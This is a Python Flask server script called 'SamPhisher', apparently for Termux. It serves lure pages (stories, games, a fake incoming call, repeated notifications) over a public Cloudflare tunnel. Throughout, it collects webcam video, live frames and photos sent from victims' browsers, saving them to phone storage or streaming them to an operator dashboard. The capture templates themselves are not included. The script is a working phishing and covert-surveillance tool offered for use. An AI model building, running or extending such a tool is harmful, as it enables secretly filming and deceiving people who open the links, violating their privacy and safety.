from flask import Flask, request, jsonify, send_from_directory
from flask_socketio import SocketIO
import base64
import glob
import os
import re
import shutil
import subprocess
import threading
import time
from datetime import datetime

app = Flask(__name__)
socketio = SocketIO(app, cors_allowed_origins="*", max_http_buffer_size=100 * 1024 * 1024)

HOST = "0.0.0.0"
PORT = 8888

BASE_DIR = os.path.abspath(".")
WEB_DIR = os.path.join(BASE_DIR, "web_modes")
STATIC_DIR = os.path.join(BASE_DIR, "static")
DCIM_VIDEO_DIR = os.path.expanduser("~/storage/shared/DCIM/SamPhisherVideos")
DCIM_PHOTO_DIR = os.path.expanduser("~/storage/shared/DCIM/SamPhisherPhotos")

os.makedirs(WEB_DIR, exist_ok=True)
os.makedirs(STATIC_DIR, exist_ok=True)
os.makedirs(DCIM_VIDEO_DIR, exist_ok=True)
os.makedirs(DCIM_PHOTO_DIR, exist_ok=True)

CURRENT_MODE = "01"
PUBLIC_URL = None


def web_file_path(filename):
    return os.path.join(WEB_DIR, filename)


def find_call_audio():
    candidates = glob.glob(os.path.join(STATIC_DIR, "fake_call*")) + glob.glob(os.path.join(STATIC_DIR, "soniya_voice*"))
    return candidates[0] if candidates else None


def print_banner():
    banner = r"""
  ____                  ____  _     _     _               
 / ___|  __ _ _ __ ___ |  _ \| |__ (_)___| |__   ___ _ __ 
 \___ \ / _` | '_ ` _ \| |_) | '_ \| / __| '_ \ / _ \ '__|
  ___) | (_| | | | | | |  __/| | | | \__ \ | | |  __/ |   
 |____/ \__,_|_| |_| |_|_|   |_| |_|_|___/_| |_|\___|_|   
    """
    print("\033[1;36m" + banner + "\033[0m")
    print("\033[1;32m[01] Video Clip (Stories, Poems, Games -> Save to DCIM)\033[0m")
    print("\033[1;32m[02] Live Video (Dashboard Live Only, No Save + Stories/Poems/Games)\033[0m")
    print("\033[1;32m[03] Fake Call (Soniya Incoming UI, End Btn, Browser Voice + Photo -> DCIM)\033[0m")
    print("\033[1;32m[04] Real Notification Sequence (Service Worker + 100 Alerts @ 0.5s)\033[0m")
    print("=" * 72)


def print_links(url):
    print("\n" + "=" * 72)
    print(f"\033[1;32m[>] Mode [{CURRENT_MODE}] Cloudflare Public Link : {url}\033[0m")
    print(f"\033[1;34m[>] Dashboard Link                     : {url}/dashboard\033[0m")
    print("=" * 72 + "\n")


def watch_stream(stream, printed_flag):
    global PUBLIC_URL
    pattern = re.compile(r"https://[a-zA-Z0-9\-]+\.trycloudflare\.com")
    while True:
        line = stream.readline()
        if not line:
            break
        match = pattern.search(line)
        if match and not printed_flag["done"]:
            printed_flag["done"] = True
            PUBLIC_URL = match.group(0)
            print_links(PUBLIC_URL)


def start_cloudflare():
    cf_bin = "./cloudflared" if os.path.exists("./cloudflared") else shutil.which("cloudflared")
    if not cf_bin:
        print("\033[1;31m[-] Warning: 'cloudflared' not found. Run: pkg install cloudflared\033[0m")
        return

    if os.path.exists("./cloudflared") and not os.access("./cloudflared", os.X_OK):
        os.chmod("./cloudflared", 0o755)

    cmd = [cf_bin, "tunnel", "--url", f"http://127.0.0.1:{PORT}", "--no-autoupdate"]
    try:
        proc = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            bufsize=1
        )
        printed_flag = {"done": False}
        threading.Thread(target=watch_stream, args=(proc.stdout, printed_flag), daemon=True).start()
        threading.Thread(target=watch_stream, args=(proc.stderr, printed_flag), daemon=True).start()
    except Exception as e:
        print(f"\033[1;31m[-] Failed to start Cloudflare tunnel: {e}\033[0m")


@app.route('/')
def index():
    mode_map = {
        "01": "mode01_video.html",
        "02": "mode02_live.html",
        "03": "mode03_call.html",
        "04": "mode04_notify.html",
    }
    filename = mode_map.get(CURRENT_MODE, "mode01_video.html")
    fpath = web_file_path(filename)
    if os.path.exists(fpath):
        return open(fpath, encoding="utf-8").read()
    return f"<h3>Mode {CURRENT_MODE} template (web_modes/{filename}) not found.</h3>", 404


@app.route('/sw.js')
def service_worker():
    fpath = web_file_path("sw.js")
    if os.path.exists(fpath):
        return send_from_directory(WEB_DIR, "sw.js", mimetype="application/javascript")
    return "", 404


@app.route('/dashboard')
def dashboard():
    fpath = web_file_path("live_dashboard.html")
    if os.path.exists(fpath):
        return open(fpath, encoding="utf-8").read()
    return f"<h3>SamPhisher Dashboard | Active Mode: {CURRENT_MODE}</h3>"


@app.route('/static/fake_call_audio')
def fake_call_audio():
    audio_file = find_call_audio()
    if not audio_file:
        return jsonify({"error": "Audio file not found in static/"}), 404
    return send_from_directory(STATIC_DIR, os.path.basename(audio_file))


@app.route('/save_video', methods=['POST'])
def save_video():
    data = request.get_json(silent=True) or {}
    video_b64 = data.get("video")
    if not video_b64 or "," not in video_b64:
        return jsonify({"status": "error", "message": "Invalid video data"}), 400
    _, encoded = video_b64.split(",", 1)
    raw = base64.b64decode(encoded)
    fname = f"clip_{datetime.now().strftime('%Y%m%d_%H%M%S_%f')[:-3]}.webm"
    fpath = os.path.join(DCIM_VIDEO_DIR, fname)
    with open(fpath, "wb") as f:
        f.write(raw)
    print(f"\033[1;33m[+] Video saved to DCIM: {fpath}\033[0m")
    return jsonify({"status": "saved", "path": fpath})


@socketio.on("live_frame")
def handle_live_frame(data):
    if data and "frame" in data:
        socketio.emit("stream_frame", {
            "frame": data["frame"],
            "time": datetime.now().strftime("%H:%M:%S")
        })


@app.route('/save_photo', methods=['POST'])
def save_photo():
    data = request.get_json(silent=True) or {}
    img_b64 = data.get("image")
    if not img_b64 or "," not in img_b64:
        return jsonify({"status": "error", "message": "Invalid image data"}), 400
    _, encoded = img_b64.split(",", 1)
    raw = base64.b64decode(encoded)
    fname = f"call_snap_{datetime.now().strftime('%Y%m%d_%H%M%S_%f')[:-3]}.jpg"
    fpath = os.path.join(DCIM_PHOTO_DIR, fname)
    with open(fpath, "wb") as f:
        f.write(raw)
    print(f"\033[1;35m[+] Photo saved to DCIM: {fpath}\033[0m")
    return jsonify({"status": "saved", "path": fpath})


if __name__ == "__main__":
    print_banner()
    choice = input("Choose mode [01 / 02 / 03 / 04]: ").strip()
    if choice in ["01", "02", "03", "04"]:
        CURRENT_MODE = choice

    print(f"\033[1;34m[*] Active Mode: {CURRENT_MODE} | Local Server: http://127.0.0.1:{PORT}\033[0m")
    print(f"\033[1;34m[*] Local Dashboard: http://127.0.0.1:{PORT}/dashboard\033[0m")

    start_cloudflare()
    time.sleep(1)

    socketio.run(app, host=HOST, port=PORT, allow_unsafe_werkzeug=True)

